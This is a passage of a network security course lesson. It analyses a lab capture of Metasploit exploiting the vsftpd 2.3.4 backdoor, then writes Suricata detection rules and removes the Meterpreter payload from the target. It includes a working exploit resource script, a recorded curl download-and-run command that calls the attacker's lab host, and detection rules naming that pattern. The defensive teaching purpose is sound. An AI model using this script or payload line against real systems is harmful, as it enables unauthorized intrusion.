+5Bueo6BNftjD13dzwMcAIoscD/jcP2zJj1hIApbA9u4V/R4c0kjHAWrPLGixmzisUDuHRBe4Nhf
glrSH/Qj9LZcsjV6xybF3WWlydpBPOXyhP3NGi40sShuBYJCqGM5xaUu8iBla5L0QGWeK08juujZ
lvoQJ2tJox7Xqa2KbUnK+JPtYpLd50lMtfM/nxEsDYXOrIpy0Y8hiDolBjr+FB8LkF1dbtFuVBWy
X3TVG6k4+WmeHGCKQBlLyS3cT3dU0AOdqQyesDmoQ9l6gXSvO55ab4Jf1jZXddm20SYSQnBpMrte
nJfoIxhZT5kgSxbfn1ydrt1O+ZJvLf42Une6ONFRWw7cx4I0Rnmut3v6s1HwRwrYfWxy0TTgiqqC
K/p/6xYC063QNU1kibQOXtPtzAm4qmBF3sEbVSYCU1nXXyteVdkpWPEWfIo9udsi49nbWTUfS4sO
FIdyGyBnBwQ/OGdymOtTrcFE8jWP2BkuBe9Tb1NStEgghWpNBSNGlkraHFyfZy3J0kFj6/svXTi0
IaL38MeIGhGEqkvjT32ScsllqTzMDaya1uFJjRh+zWbgWoEIIoeRbnrDgX2aAef+VZUNAirzIwBV
FjVwRWWntGklZDyTQxrDHFvUuZ3alRxDfpRAjhyIGHBEn9FiFzOadORqIgw5QKQi4chX42OSVmc2
XUZkf26a0kcvG49aNCVRUznU4EMzSlw9xnMp/yhcnXmStBgidhKjjl53N82x6NCaAN6NoGN8zUOp
/gN+TJf18Wftoqe9d55upH13xEVgQc+bUQvvS7HPGAiPieO0tPSWUJSK+iX4ibQNROw9eiNnon/7
P9WPAEA9cI2zMxB1nt4RbgPtm8ePxyrYaLiwP2WxTOEBudtAyIJzLOHUCOqJRNDE0Vr4Xdk3seXJ
Jhp1nt7+WyGQphGrW5IfUHgSLe6WeSqW44RspDC9ML9HwU1YnPHjo81KmBRr6ZDUpYDiYfdXa425
Zft8Y5ZWEMHF+I2cwT5+gcNxjbMBAAX4L8aTbuErnJ1RIzrJ8Llj4QyGcb7Ktw7ZZnMylARy0kAM
gGNf9mcSzyg1yEygsQCNYHHMsEC/+wfWCs83fNSMhoRe0+R+Mfx5300dGKQnOI8apOoC1+l8VsgK
2em3kEfol2fXL6nqIZvySbrZkLwMJm/zByFNnJu5j2oJL5JaQu91LlpwjCJ6EYplBj4fKlt4pjnN
PV199EGlFU06cFx+BL5cTwdEzNqL8v/4MM3/cOY//s+HaT7hwsGBVeQGbrrzwx8BO2W+//WUAc7W
Xfc/65bwzymj9a+K/+0o//u7XK+d/xhAVVPwbP2q+c/5r8oCVv0PBplHDdZMAAA=
B64
# Print its SHA-256 to compare with the value below
sha256sum mtr-run.pcap
# Count its packets and show when it starts and ends, in UTC
TZ=UTC capinfos -c -a -e mtr-run.pcap
```

```text
67a9c9392223429c73133a5e9e8e4f7e5a15da1bb233bfb2d68f81c3d993a667  mtr-run.pcap
File name:           mtr-run.pcap
Number of packets:   90
First packet time:   2026-12-05 23:50:47.218203
Last packet time:    2026-12-05 23:51:02.446294
```

The hash must be `67a9c9392223429c73133a5e9e8e4f7e5a15da1bb233bfb2d68f81c3d993a667`. If it isn't, a line of the text was lost in copying: copy the block again. The capture holds 90 packets from about fifteen seconds of the lab.

Now list who opened a connection to whom, and read the conversations.

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# List every connection opening (SYN set, ACK clear) in UTC: time, caller, callee; tcpdump's "reading from file" note on stderr is dropped
TZ=UTC tcpdump -n -r mtr-run.pcap 'tcp[tcpflags] & (tcp-syn|tcp-ack) == tcp-syn' 2>/dev/null | awk '{print $1, $3, $4, $5}'
# Print stream 4 as text: what the module typed into the backdoor's shell on port 6200
tshark -r mtr-run.pcap -q -z follow,tcp,ascii,4
# Print the start of stream 5, the download, cut to 100 characters a line
tshark -r mtr-run.pcap -q -z follow,tcp,ascii,5 | head -n 21 | cut -c1-100
# Print the first six data packets of the session on port 4444: sender, size, and the first 28 bytes as hex
tshark -r mtr-run.pcap -Y 'tcp.port == 4444 && tcp.len > 0' -T fields -e ip.src -e tcp.len -e tcp.payload | cut -c1-80 | head -n 6
```

```text
23:50:47.218203 10.66.6.101.45723 > 10.66.6.100.6200:
23:50:47.220582 10.66.6.101.35711 > 10.66.6.100.21:
23:50:55.190537 10.66.6.101.42939 > 10.66.6.100.6200:
23:50:55.194027 10.66.6.101.33443 > 10.66.6.100.21:
23:50:55.212927 10.66.6.101.46479 > 10.66.6.100.6200:
23:50:55.224363 10.66.6.100.39848 > 10.66.6.101.8080:
23:50:55.417778 10.66.6.100.47463 > 10.66.6.101.4444:

===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 4
Node 0: 10.66.6.101:46479
Node 1: 10.66.6.100:6200
3
id

	24
uid=0(root) gid=0(root)

105
curl -so ./avFETUQPyd http://10.66.6.101:8080/xK-jx6buDajlOw_CLNtUUg;chmod +x ./avFETUQPyd;./avFETUQPyd&

===================================================================

===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 5
Node 0: 10.66.6.100:39848
Node 1: 10.66.6.101:8080
176
GET /xK-jx6buDajlOw_CLNtUUg HTTP/1.1
User-Agent: curl/7.18.0 (i486-pc-linux-gnu) libcurl/7.18.0 OpenSSL/0.9.8g zlib/1.2.3.3 libidn/1.1
Host: 10.66.6.101:8080
Accept: */*

	2896
HTTP/1.1 200 OK
Content-Type: text/html
Connection: close
Server: Apache
Content-Length: 1188612

.ELF....................vG..4...,.......4. ...(.........................................p...p/..p/..
10.66.6.101	387	bd5b48cfbd5b48cfbd5b48cfbd5b48cfbd5b48cfbd5b48cfbd5b49a4bd5b48cf
10.66.6.100	397	d0a6801fd0a6801fd0a6801fd0a6801fd0a6801fd0a6801fd0a6816ad0a6801e
10.66.6.101	128	746a4f76746a4f76746a4f76746a4f76746a4f76746a4f77746a4f1e746a4f76
10.66.6.100	144	0b33d6141c4ba85cfabd9429805a2ebd0743fa170b33d6150b33d66c0b33d615
10.66.6.101	128	4a076bf65d7f15bebb8929cbc16e935f467747f54a076bf74a076b9e4a076bf6
10.66.6.100	336	85e0bd869298c3ce746effbb0e89452f8990918585e0bd8785e0bcbe85e0bd87
```

Start with the first list, seven connection openings in time order.

- Twice, Kali knocked on the target's port 6200 and then opened an FTP connection to port 21. The first pair is the automatic check and the second is the exploit, as in [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7).
- Kali's third connection to port 6200, at 23:50:55.213, is the backdoor's shell.
- Eleven milliseconds later the target, 10.66.6.100, opened a connection *out* to Kali's port 8080. Under two tenths of a second after that it opened another, to Kali's port 4444. A server that only ever answers started two connections of its own.

Stream 4 is the backdoor's shell. As before, a size with nothing in front of it came from the side that opened the connection, here Kali, and an indented size came from the other side. The module sent `id` and got `uid=0(root)`. Then it sent one line of 105 bytes with three commands in it: use `curl` to save a URL on Kali's port 8080 as `./avFETUQPyd`, make that file runnable with `chmod +x`, and run it in the background. That line is the fetch payload, exactly as it crossed the network. The file name is the one `find` printed on the target, and the `./` is why it landed in `/`: that is the folder the backdoor's shell was standing in.

Stream 5 is the download. The request names its client program in the `User-Agent` line: `curl/7.18.0`, the target's own copy. The answer claims to come from a server called `Apache` and to be `text/html`, with a `Content-Length` of 1,188,612 bytes. Neither claim is true. There is no Apache on Kali; the console's download server wrote that header. And the body begins with a dot followed by `ELF`. `tshark` prints a dot for a byte it can't show as text; the byte is 7F in hexadecimal, and those four bytes are how every Linux program file begins. A file whose first bytes say "program" under a header that says "web page" is worth an alert by itself.

The last six lines are the first data packets of the session on port 4444, as hexadecimal. There is no text to read here, and that is the first thing to notice. But there is a pattern. In the first packet the same four bytes, `bd5b48cf`, repeat six times before anything changes.

Metasploit's own code documentation explains it. A Meterpreter packet starts with a 32-byte header: a 4-byte key, a 16-byte session identifier, 4 bytes of flags that say whether the rest is encrypted, a 4-byte length and a 4-byte packet type. The key is random for every packet and none of its bytes is zero. Everything after the key is combined with the key, four bytes at a time, using **XOR** (exclusive or). XOR has a property that matters here: zero combined with the key gives the key. So wherever the header holds zeros, the wire shows the key again.

- **Packet 1**, from Kali: the key, then the key four more times, so the session identifier was all zeros, then the key once more, so the flags were zero: not encrypted. The next four bytes, `bd5b49a4`, differ from the key only at the end, and undoing the XOR gives 363. The packet is 387 bytes, and 363 is exactly what is left after the key, the identifier and the flags, which take 24 bytes.
- **Packet 3**, from Kali: the group in the flags position is `746a4f77` where the key is `746a4f76`. They differ by one, so the flags field holds 1, which the same documentation lists as AES-256 encryption. From here on the packet contents are encrypted.
- **Packet 4**, from the target: the session identifier is no longer zeros.

The contents are hidden after the first exchange. The header's shape is not, and a rule can match a shape.

### Check your understanding

1. In the list of connection openings, which two lines would you show to prove the target was taken over, and what makes them stand out without reading any contents?
2. The download's response says its server is `Apache` and its content is `text/html`. What shows that neither is true, and why is the mismatch useful to a defender?
3. In the session's first packet the same four bytes appear six times in a row. What are those bytes, and what does the repeating tell you about the fields underneath?

## Rules for what the session must do

### The problem

Reading a capture by hand found this session once. Imani needs the sensor to find the next one without her. She also needs to know which of her detections a tester, or an intruder, can switch off by changing one option, and which they can't. So each trace becomes a rule, and each rule gets an honest note about its limits.

### Worked example: rules for what you saw

Each trace becomes one rule. Four keywords are new since [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7), described here from Suricata 7.0.3's own keyword list. `distance` ties a `content` match to the one before it; `distance:0` means "anywhere after it". `file.data` makes `content` match inside a file being transferred, here the body of an HTTP response. `byte_test` reads some bytes at an offset as a number and compares it with a value. `byte_extract` reads some bytes at an offset and stores them under a name, so that a later `byte_test` can compare against them. The fourth rule reuses `flags:S` from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s Try it, which matches the first packet of a connection.

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# Write local.rules: one rule for each trace the session left on the wire
cat > local.rules <<'EOF'
alert tcp any any -> $HOME_NET any (msg:"NSLAB download-and-run command line sent in clear text"; flow:established,to_server; content:"http://"; content:"chmod +x"; distance:0; classtype:attempted-admin; sid:1000711; rev:1;)
alert http any any -> $HOME_NET any (msg:"NSLAB Linux program (ELF) in an HTTP response"; flow:established,to_client; file.data; content:"|7F|ELF"; depth:4; classtype:trojan-activity; sid:1000712; rev:1;)
alert tcp any any -> any any (msg:"NSLAB packet shaped like a Meterpreter header, mask repeats at byte 20"; flow:established; dsize:>32; byte_test:4,>,0,0; byte_extract:3,0,mask; byte_test:3,=,mask,20; classtype:trojan-activity; sid:1000713; rev:1;)
alert tcp 10.66.6.100 any -> any any (msg:"NSLAB lab server starts a connection of its own"; flags:S; classtype:policy-violation; sid:1000714; rev:1;)
EOF
# Start with an empty log folder
rm -rf out && mkdir out
# Run Suricata on the capture with only these rules (-S), logs in out/ (-l), checksum checks off (-k none); its screen output goes to a file
suricata -r mtr-run.pcap -S local.rules -l out/ -k none > suricata-screen.txt 2>&1
# Count the alerts by rule ID, message and destination port
jq -r 'select(.event_type == "alert") | [.alert.signature_id, .alert.signature, .dest_port] | @tsv' out/eve.json | sort | uniq -c
# Count the separate connections (flow_id) behind each rule
jq -r 'select(.event_type == "alert") | [.alert.signature_id, .flow_id] | @tsv' out/eve.json | sort -u | cut -f1 | uniq -c
# Print what Suricata's HTTP log recorded about the download
jq -c 'select(.event_type == "http") | .http' out/eve.json
```

```text
      1 1000711	NSLAB download-and-run command line sent in clear text	6200
      1 1000712	NSLAB Linux program (ELF) in an HTTP response	39848
     13 1000713	NSLAB packet shaped like a Meterpreter header, mask repeats at byte 20	4444
     13 1000713	NSLAB packet shaped like a Meterpreter header, mask repeats at byte 20	47463
      1 1000714	NSLAB lab server starts a connection of its own	4444
      1 1000714	NSLAB lab server starts a connection of its own	8080
      1 1000711
      1 1000712
      1 1000713
      2 1000714
{"hostname":"10.66.6.101","http_port":8080,"url":"/xK-jx6buDajlOw_CLNtUUg","http_user_agent":"curl/7.18.0 (i486-pc-linux-gnu) libcurl/7.18.0 OpenSSL/0.9.8g zlib/1.2.3.3 libidn/1.1","http_content_type":"text/html","http_method":"GET","protocol":"HTTP/1.1","status":200,"length":5688}
```

All four rules fired. Take them in order.

- **1000711** matches the command line: the text `http://` followed later by `chmod +x`, sent to a lab machine in clear text. It fired once, on the backdoor's shell. It doesn't care which download program was named.
- **1000712** matches the download: an HTTP response to a lab machine whose body starts with the four bytes of a Linux program. Its port in the table, 39848, is the target's end of the connection, because the rule looks at traffic going to the client.
- **1000713** matches the header's shape. It asks for a packet with more than 32 bytes of data, whose first four bytes are not zero, and whose three bytes at offset 20 equal its first three bytes. That is the flags field showing the key, which happens whether the flags hold 0 or 1. It fired 26 times, 13 in each direction.
- **1000714** matches the lab server sending the first packet of any connection. It fired twice: the download and the session.

The second table is the one for a report. Twenty-six alerts from rule 1000713 are one connection. Group by `flow_id` before you count, as in [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7).

The last line is from Suricata's own HTTP log, which needs no rule at all: the URL, the client program, status 200, the claimed type. Its `length` of 5688 is how much of the body this cut capture holds, not the size of the real download.

Be honest about each rule's limits, because an intruder reads the same option list you did. Rule 1000711 needs the command line to cross the wire in clear text; it did only because this backdoor's shell is unencrypted. Rule 1000712 needs the download to be plain HTTP, and the payload list has `https` versions. Rule 1000713 needs Meterpreter to speak directly over TCP with each packet starting at the beginning of its header; it can also match unrelated traffic that happens to repeat three bytes at that distance, so on a busy network it is a lead to check and not a verdict. Rule 1000714 reads no content at all and survives every one of those changes. Its cost is the one [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s Try it found: it is only usable for machines that have no business starting connections, or with a list of the few they may start.

How much would an off-the-shelf rule set have caught?

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# Start with an empty log folder for the second run
rm -rf out-et && mkdir out-et
# Run Suricata again with its installed rule file, the ET Open set from Lesson 6.6; loading tens of thousands of rules takes a few seconds
suricata -r mtr-run.pcap -l out-et/ -k none > suricata-et-screen.txt 2>&1
# Show how many rules loaded
grep -o '[0-9]* rules successfully loaded' out-et/suricata.log
# Count the alerts by rule ID, message and destination port
jq -r 'select(.event_type == "alert") | [.alert.signature_id, .alert.signature, .dest_port] | @tsv' out-et/eve.json | sort | uniq -c
```

```text
53432 rules successfully loaded
      1 2100498	GPL ATTACK_RESPONSE id check returned root	46479
```

Of the 53,432 rules in the course's copy of ET Open, downloaded on November 15, 2026, one fired, once: `GPL ATTACK_RESPONSE id check returned root`, on the backdoor's shell, where the module sent `id` to confirm it had a shell. In [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) the same rule fired twice, because the script also asked `id` through its clear-text session. This time the session's commands were encrypted. Nothing in the set alerted on the command line, on the program arriving over HTTP or on the session. A rule set with a different date may answer differently. The pattern is the same as last time: the stock rules caught a side effect, and rules written from your own evidence covered the event.

ATT&CK has names for what the capture showed. Bringing a tool into a compromised machine from outside is T1105, **Ingress Tool Transfer**; its page names `curl` and `wget` among the programs used for it on Linux. Running commands through `sh` is T1059.004, Unix Shell, as before. Reading the two account files is T1003.008.

### Check your understanding

4. Rule 1000713 produced 26 alerts and the second table gives it a 1. Which number belongs in a report, and what is one change by the tester that would make this rule miss a real Meterpreter session?
5. Rule 1000714 reads no packet contents. Why does that make it the hardest of the four to avoid, and what does it cost to use?
6. The stock rule set fired once on this capture and twice on [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s. What did it match here, and why only once?

## Finding it on the target and removing it

### The problem

A rule says that a session exists. It doesn't say which process it is, which file that process came from, or whether it is still running. Naledi wants the thing gone, and gone has to mean more than a closed connection. Imani needs a way to go from a connection to a process and from a process to a file, to record what she finds before she destroys it, and to know what is still wrong afterward.

### Worked example: find it on the target and remove it

This part needs both lab VMs, as [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8) left them. If Kali was shut down since then, run that lesson's first block again before this one: it starts the database and proves the lab is closed. The script below uses the `nslab` workspace; if you deleted it, change the script's first line to `workspace -a nslab`, as in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8). You also need to work in two windows at once, so read the whole example through before you start.

The session is opened under [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)'s `scope.txt`, which is still in the folder: one target, the same module and payload, nothing uploaded, and the payload files removed at the end.

The block below opens a session and then holds it open for 75 seconds. During that time you work at the target's own console window. Get the console ready first: log in with the account Rapid7's Metasploitable 2 page gives, and run `sudo -v` so that `sudo` asks for the password now and not in the middle. If 75 seconds is too short for you, raise the number on the `sleep 75` line.

Start the block on Kali.

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# Write hold.rc: open a session, then wait 75 seconds while you work at the target's console
cat > hold.rc <<'RC'
workspace nslab
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.66.6.100
set LHOST 10.66.6.101
set FETCH_SRVHOST 10.66.6.101
run -z
sleep 6
sessions -l
sessions -i 1 -C "getpid"
sleep 75
sessions -l
exit
RC
# Run the script
msfconsole -q -r hold.rc
```

As soon as Kali prints `Meterpreter session 1 opened`, go to the target's console and type these.

**Linux**

```bash
# Clear the screen
clear
# Show which process holds the connection to port 4444
sudo netstat -tnp | grep :4444
# Keep that process ID in P
P=$(sudo netstat -tnp | grep :4444 | awk '{print $7}' | cut -d/ -f1)
# Show the program file behind the process
sudo readlink /proc/$P/exe
# List ordinary files in / that only root may read, write and run
sudo find / -maxdepth 1 -type f -perm 700
# Record the running program's SHA-256 before touching it
sudo sha256sum $(sudo readlink /proc/$P/exe)
# Stop the process
sudo kill $P
```

`netstat` prints the connection to 10.66.6.101 port 4444 with the owning process at the end of the line, in the form you saw through the session in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8). On the course's target it printed the target's port 47469 and `4728/qViFiQYJM`: process 4728, the number `getpid` reported on Kali. `readlink` then printed `/qViFiQYJM`: the kernel's own record of which file the process was started from. `find` printed four names: `/qViFiQYJM`, `/avFETUQPyd`, `/DSRHoXCtTAxl` and `/hSVdMDOdVFSS`. That is one file for each session opened in this sitting, three in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8) and this one, and three of those sessions were closed minutes before. If you restored the target before this lesson, you will see one name. `sha256sum` printed a 64-character hash that began `4f803e28`. In the course's development pass the same step, on another run's file, gave a hash that began `429b47b7`. The file differs from run to run, so a hash taken from one incident won't find the next one. Record it anyway: it identifies this file in your notes and in any copy you keep as evidence.

Then `kill`. Give it a few seconds and finish at the same console.

**Linux**

```bash
# Count connections to port 4444 now
sudo netstat -tnp | grep -c :4444
# Delete the leftover program files
sudo find / -maxdepth 1 -type f -perm 700 -delete
# Count what is left
sudo find / -maxdepth 1 -type f -perm 700 | wc -l
```

On the course's target the first count was `0`, the delete printed nothing, and the last count was `0`.

Now look at what Kali printed while you worked.

```text
[*] Processing hold.rc for ERB directives.
resource (hold.rc)> workspace nslab
[*] Workspace: nslab
resource (hold.rc)> use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
resource (hold.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (hold.rc)> set LHOST 10.66.6.101
LHOST => 10.66.6.101
resource (hold.rc)> set FETCH_SRVHOST 10.66.6.101
FETCH_SRVHOST => 10.66.6.101
resource (hold.rc)> run -z
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 10.66.6.100:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (10.66.6.101:4444 -> 10.66.6.100:47469) at 2026-12-05 18:52:59 -0500
[*] Session 1 created in the background.
resource (hold.rc)> sleep 6
resource (hold.rc)> sessions -l

Active sessions
===============

  Id  Name  Type                   Information                        Connection
  --  ----  ----                   -----------                        ----------
  1         meterpreter x86/linux  root @ metasploitable.localdomain  10.66.6.101:4444 -> 10.66.6.100:47469 (10.66.6.100)

resource (hold.rc)> sessions -i 1 -C "getpid"
[*] Running 'getpid' on meterpreter session 1 (10.66.6.100)
Current pid: 4728
resource (hold.rc)> sleep 75
[*] 10.66.6.100 - Meterpreter session 1 closed.  Reason: Died
resource (hold.rc)> sessions -l

Active sessions
===============

No active sessions.

resource (hold.rc)> exit
```

Partway through the script's wait, the console reported `Meterpreter session 1 closed.  Reason: Died`, and the second `sessions -l` says there are no active sessions. The tester did not close this one. The defender did, from the target, and the tester's console could only report it.

Three cautions about that cleanup.

- **Killing the process was not the end.** After `kill`, the connection count was zero and four program files were still on disk. Stopping what runs and removing what was installed are two jobs, and the second is the one that gets forgotten.
- **The delete command is a lab shortcut.** It removes every ordinary file in `/` with that exact permission. That was safe here because the course had looked first and the only such files were the four payloads. On a real machine you copy each file somewhere safe as evidence, then delete it by its name, and you never delete by pattern on a system you haven't inspected.
- **A killed session says nothing about how it got in.** The backdoored FTP service is still running, and the same script would open a new session in seconds. The fix is [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s fix, followed by the same retest. And the seven password hashes left this machine in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8), while a session like this one was open. On a real server every one of those passwords is changed, because the hashes are fast ones.

Finish the lab the way the scope says, starting on Kali. The block counts the files in the loot folder, deletes the `nslab` workspace and counts again.

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# Count the files in the loot folder
ls ~/.msf4/loot | wc -l
# Delete the nslab workspace with everything stored in it (hosts, services, loot and credential records), then list the workspaces left
msfconsole -q -x "workspace -d nslab; workspace; exit"
# Count the files in the loot folder again
ls ~/.msf4/loot | wc -l
```

```text
14
[*] Deleted workspace: nslab
* default
0
```

The folder held fourteen files before and none after, and the block never named a file: deleting the workspace removed the loot files from disk along with everything the database held for `nslab`. That is convenient in a lab and a trap on a real test, where a workspace deleted to tidy up takes the record of the work with it. Write the report and keep whatever the rules of engagement say to keep before you delete anything. Then shut Kali down normally. Power the target off and restore its clean snapshot from PowerShell on your PC, as the setup page shows.

### Check your understanding

7. After `sudo kill $P` the connection count was zero. Name two things that were still wrong with the machine.
8. `sha256sum` gave a hash that began `4f803e28` for this run's file and `429b47b7` for another run's. What does that mean for finding the next incident by hash, and why record the hash anyway?
9. The tester's console printed `Reason: Died` although the tester closed nothing. What happened, and what would the same script do if it were run again now?

## Common mistakes

**Believing what a response says about itself.** The download claimed to be a web page from Apache, and it was a program from the tester's console. Compare the first bytes of a transferred file with the type its header claims.

**Counting alert lines as events.** Rule 1000713 printed 26 alert lines for one connection. Group alerts by `flow_id` before you count them or report them.

**Trusting a file hash to find the next incident.** The payload file's hash changed from run to run. Detections built on what the tool must do, such as a server starting a connection or a program arriving in a web response, lasted longer than a detection built on one file.

**Stopping the process and calling it fixed.** The files were still there, the way in was still open, and the hashes had already been read. Removal, the fix and new passwords are three separate jobs.

**Deleting by pattern on a machine you haven't inspected.** The one-line delete was safe in the lab because the course had listed the files first. On a real machine, copy each file as evidence and delete it by name.

## Try it

This exercise takes about 30 minutes. Parts 1 and 2 run in WSL2 Ubuntu in `~/m22lab/mtr` and need `mtr-run.pcap` and `local.rules` from the worked examples; if they are missing, rerun the blocks that make them. Nothing in them needs sudo or the network. Part 3 is optional and needs the two lab VMs.

**Part 1: A rule from the request line**

Purpose: use what the target said about itself, and see how long such a detection lasts.

Do: alert when a lab machine makes a web request that names `curl` as its client program.

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# Write ua.rules: a lab server whose web request names curl as the client program
cat > ua.rules <<'EOF'
alert http $HOME_NET any -> any any (msg:"NSLAB lab server fetches a URL with curl"; flow:established,to_server; http.user_agent; content:"curl/"; startswith; classtype:policy-violation; sid:1000715; rev:1;)
EOF
# Start with an empty log folder
rm -rf out-ua && mkdir out-ua
# Run Suricata with only this rule
suricata -r mtr-run.pcap -S ua.rules -l out-ua/ -k none > suricata-ua-screen.txt 2>&1
# Print each alert: source, destination, port and the client program named in the request
jq -r 'select(.event_type == "alert") | [.src_ip, .dest_ip, .dest_port, .http.http_user_agent] | @tsv' out-ua/eve.json
```

```text
10.66.6.100	10.66.6.101	8080	curl/7.18.0 (i486-pc-linux-gnu) libcurl/7.18.0 OpenSSL/0.9.8g zlib/1.2.3.3 libidn/1.1
```

Expected: one alert, the target requesting a URL from Kali's port 8080, with the full client string. Two keywords are new: `http.user_agent` makes the next `content` look only at that header, and `startswith` requires the match to be at its beginning. Now look at the payload options table in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8). Which single option would the tester change to make this rule miss, and which of rules 1000711 to 1000714 would still fire after that change?

**Part 2: Measure the session without reading it**

Purpose: see what a defender can say about an encrypted session from sizes and times alone.

Do: list the capture's conversations and find when the session's data starts and stops.

**Linux**

```bash
# Stand in the lesson folder
cd ~/m22lab/mtr
# List every TCP conversation in the capture: the two ends, frames and bytes each way, start time and duration
tshark -r mtr-run.pcap -q -z conv,tcp
# Print when the session's first and last data packets were seen, in seconds from the start of the capture
tshark -r mtr-run.pcap -Y 'tcp.port == 4444 && tcp.len > 0' -T fields -e frame.time_relative | sed -n '1p;$p'
```

```text
================================================================================
TCP Conversations
Filter:<No Filter>
                                                           |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                                           | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
10.66.6.100:47463          <-> 10.66.6.101:4444                21 3177 bytes      16 5205 bytes      37 8382 bytes     8.199575000         7.0277
10.66.6.101:35711          <-> 10.66.6.100:21                   6 498 bytes       8 521 bytes      14 1019 bytes     0.002379000         7.8010
10.66.6.101:33443          <-> 10.66.6.100:21                   6 458 bytes       7 495 bytes      13 953 bytes     7.975824000         0.6981
10.66.6.101:46479          <-> 10.66.6.100:6200                 6 428 bytes       7 578 bytes      13 1006 bytes     7.994724000         7.2334
10.66.6.100:39848          <-> 10.66.6.101:8080                 4 6064 bytes       5 514 bytes       9 6578 bytes     8.006160000         0.1309
10.66.6.101:45723          <-> 10.66.6.100:6200                 1 60 bytes        1 74 bytes        2 134 bytes     0.000000000         0.0004
10.66.6.101:42939          <-> 10.66.6.100:6200                 1 60 bytes        1 74 bytes        2 134 bytes     7.972334000         0.0007
================================================================================
8.372927000
15.098978000
```

Expected: seven conversations and two times. From the table and the two numbers, answer three questions. How long after the capture began did the session send its first data, and how long after the download began was that? Which conversation other than the session stayed open for about as long as the session did, and what was it? Remember that this capture is cut: which row's byte count is far smaller than the real traffic, and how do you know the real size?

**Part 3: Change the download program (optional, lab VMs)**

Purpose: watch a detection break when the tester changes one option, and see which detections don't.

Do: with both VMs running and the target restored to its clean snapshot, in `~/m22lab/mtr` on Kali, copy [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)'s `session.rc` to `session2.rc` and add the line `set FETCH_COMMAND WGET` before `run -z`. Run it with `msfconsole -q -r session2.rc`. Then power the target off and restore its snapshot.

Expected: a Meterpreter session opens exactly as before. Say which of the lesson's five rules depend on a choice the tester is free to change, and which depend on something the payload has to do.

## Summary

- The payload's options predicted four traces, and all four were found: a command line, a web request, a file on disk and a connection back.
- A server that only ever answers started two connections of its own, and who called whom is visible without reading any contents.
- The download claimed to be a web page, and its first four bytes were those of a Linux program.
- The session's contents were encrypted after the first exchange, but its header keeps a shape, because a field of zeros shows the packet's XOR key again.
- Rules for the command line, the download, the header's shape and the server calling out all fired where the stock rule set caught only the module's `id`; the rule built on what the payload has to do is the one a tester can't switch off.
- Removing a session means finding the process, recording and removing its files, closing the way in and changing every password whose hash was read.

### Key terms

- **XOR:** Exclusive or, a way of combining two values bit by bit; combining a value with zero leaves it unchanged, which is why a zero field shows the key.
- **Ingress tool transfer:** ATT&CK technique T1105: bringing a tool or other file into a compromised machine from outside.

## Check your answers

1. **The two lines where 10.66.6.100 opens connections to 10.66.6.101, on ports 8080 and 4444.** In every other line Kali is the caller. A server that only answers started two connections about two tenths of a second after the backdoor's shell was opened.
2. **There is no Apache on Kali, and the body begins with the four bytes that start every Linux program file.** The console's download server wrote both header lines. A file whose first bytes disagree with the type its header claims is a trace a defender can match without reading anything secret.
3. **They are the packet's random key, and the fields underneath hold zeros.** Everything after the key is XORed with it, and zero combined with the key gives the key, so the all-zero session identifier and the zero flags show the key again.
4. **One, the number of connections.** The rule misses if the session doesn't run directly over TCP with a packet starting at its header, for example with one of the `https` payloads.
5. **It matches something every reverse payload has to do: the target opens a connection.** No payload option hides that. The cost is that the rule is only usable for machines that have no business starting connections, or with a list of the few they may start.
6. **The module's own `id` on the backdoor's shell, answered with `uid=0(root)`.** In [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) the script also asked `id` through a clear-text session. Here the session's commands were encrypted, so there was no second match.
7. **The program files were still on disk and the way in was still open.** Also acceptable: the password hashes had already been copied off the machine, so the passwords need changing.
8. **The file differs from run to run, so this hash won't match the next one.** Record it anyway: it identifies this file in your notes and in any copy you keep as evidence.
9. **The defender killed the process on the target, and the console could only report the loss.** Run again now, the script would open a new session in seconds, because the backdoored FTP service is still running.

**Try it answers.**

1. The real run printed one alert: 10.66.6.100 to 10.66.6.101 port 8080, with the `curl/7.18.0` client string. **Changing `FETCH_COMMAND` makes it miss, since the request then names a different program. Rules 1000711 to 1000714 still fire: none of them reads the client name. The course confirmed this by running Part 3 with `WGET`.**
